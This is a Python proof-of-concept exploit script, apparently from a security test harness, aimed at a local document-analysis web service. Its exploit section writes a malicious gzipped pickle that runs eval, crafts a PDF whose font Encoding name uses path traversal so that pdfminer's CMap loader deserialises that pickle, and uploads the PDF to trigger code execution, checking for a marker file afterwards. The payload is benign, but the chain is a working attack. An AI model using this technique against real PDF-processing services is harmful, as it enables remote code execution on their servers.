import sys
import os
import pickle
import gzip
import struct
import time
import urllib.request
import urllib.error
import io

BENIGN = '--benign' in sys.argv

APP_URL = 'http://127.0.0.1:8000'

# Wait for server
for i in range(40):
    try:
        r = urllib.request.urlopen(APP_URL + '/health', timeout=2)
        break
    except Exception:
        time.sleep(0.5)

if BENIGN:
    # Send a simple text file
    boundary = b'----BenignBoundary123'
    body = b''
    body += b'--' + boundary + b'\r\n'
    body += b'Content-Disposition: form-data; name="files"; filename="hello.txt"\r\n'
    body += b'Content-Type: text/plain\r\n\r\n'
    body += b'Hello world, this is a benign test file.\r\n'
    body += b'--' + boundary + b'\r\n'
    body += b'Content-Disposition: form-data; name="options"\r\n\r\n'
    body += b'{"provider": "local", "check_plagiarism": false, "check_ai": false}\r\n'
    body += b'--' + boundary + b'--\r\n'
    req = urllib.request.Request(
        APP_URL + '/api/v1/analyze',
        data=body,
        headers={'Content-Type': 'multipart/form-data; boundary=' + boundary.decode()},
        method='POST'
    )
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        print(f'{resp.status} {resp.read().decode()}')
    except urllib.error.HTTPError as e:
        print(f'{e.code} {e.read().decode()}')
    sys.exit(0)

# --- EXPLOIT ---

# Step 1: Create malicious pickle payload that creates a file in /tmp/vexds_watch/
class Exploit(object):
    def __reduce__(self):
        # Create a file in /tmp/vexds_watch/
        return (eval, ("__import__('os').makedirs('/tmp/vexds_watch', exist_ok=True) or open('/tmp/vexds_watch/pwned', 'w').write('exploited') or {}",))

pickle_data = pickle.dumps(Exploit(), protocol=2)
gz_data = gzip.compress(pickle_data)

# Step 2: Write the malicious pickle.gz to /tmp/
pickle_path = '/tmp/exploit.pickle.gz'
with open(pickle_path, 'wb') as f:
    f.write(gz_data)

# Step 3: Craft a malicious PDF that references a CMap pointing to our pickle file
# The CMap name needs to resolve to /tmp/exploit.pickle.gz
# _load_data looks in CMAP_PATH (default /usr/share/pdfminer/) and pdfminer's cmap dir
# It does: os.path.join(directory, "%s.pickle.gz" % name)
# So if directory is /usr/share/pdfminer/ and name is "../tmp/exploit",
# path becomes /usr/share/pdfminer/../tmp/exploit.pickle.gz = /tmp/exploit.pickle.gz

# We need a PDF that uses a CMap with a name like "../tmp/exploit"
# In PDF, CMap is specified in font resources via Encoding or CMapName
# The CMap name flows through get_cmap() -> CMapDB.get_cmap_name() -> _load_data()

# Let's build a minimal PDF that triggers CMap loading with our traversal name

cmap_name = b'../../tmp/exploit'

# Build a CMap stream that will be referenced
# Actually, looking at pdfminer source more carefully:
# When a Type0 font has an Encoding that is a name (not a stream),
# pdfminer calls CMapDB.get_cmap() with that name string.
# get_cmap calls _load_data which looks up the pickle file.

# So we need a Font dict with /Encoding set to our traversal name

def build_pdf():
    # Minimal PDF with a page that uses a Type0 font with malicious CMap encoding name
    objects = []
    
    # Object 1: Catalog
    objects.append(b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj')
    
    # Object 2: Pages
    objects.append(b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj')
    
    # Object 3: Page
    objects.append(b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>\nendobj')
    
    # Object 4: Content stream - use the font to trigger CMap loading
    stream_content = b'BT /F1 12 Tf <0041> Tj ET'
    objects.append(b'4 0 obj\n<< /Length ' + str(len(stream_content)).encode() + b' >>\nstream\n' + stream_content + b'\nendstream\nendobj')
    
    # Object 5: Type0 Font with malicious Encoding
    objects.append(b'5 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /MaliciousFont /Encoding /' + cmap_name + b' /DescendantFonts [6 0 R] >>\nendobj')
    
    # Object 6: CIDFont
    objects.append(b'6 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MaliciousFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>\nendobj')
    
    # Build PDF
    pdf = b'%PDF-1.4\n'
    offsets = []
    for obj in objects:
        offsets.append(len(pdf))
        pdf += obj + b'\n'
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 ' + str(len(objects) + 1).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for offset in offsets:
        pdf += f'{offset:010d} 00000 n \n'.encode()
    
    pdf += b'trailer\n'
    pdf += b'<< /Size ' + str(len(objects) + 1).encode() + b' /Root 1 0 R >>\n'
    pdf += b'startxref\n'
    pdf += str(xref_offset).encode() + b'\n'
    pdf += b'%%EOF\n'
    
    return pdf

pdf_data = build_pdf()

# Step 4: Upload the PDF to trigger the vulnerability
boundary = b'----ExploitBoundary456'
body = b''
body += b'--' + boundary + b'\r\n'
body += b'Content-Disposition: form-data; name="files"; filename="malicious.pdf"\r\n'
body += b'Content-Type: application/pdf\r\n\r\n'
body += pdf_data + b'\r\n'
body += b'--' + boundary + b'\r\n'
body += b'Content-Disposition: form-data; name="options"\r\n\r\n'
body += b'{"provider": "local", "check_plagiarism": false, "check_ai": false}\r\n'
body += b'--' + boundary + b'--\r\n'

req = urllib.request.Request(
    APP_URL + '/api/v1/analyze',
    data=body,
    headers={'Content-Type': 'multipart/form-data; boundary=' + boundary.decode()},
    method='POST'
)

try:
    resp = urllib.request.urlopen(req, timeout=15)
    print(f'Response: {resp.status} {resp.read().decode()}')
except urllib.error.HTTPError as e:
    print(f'HTTP Error: {e.code} {e.read().decode()}')
except Exception as e:
    print(f'Error: {e}')

# Give it a moment to process
time.sleep(1)

# Verify
if os.path.exists('/tmp/vexds_watch/pwned'):
    print('SUCCESS: Exploit triggered, file created in /tmp/vexds_watch/')
else:
    print('Exploit may not have triggered yet or CMap name needs adjustment')
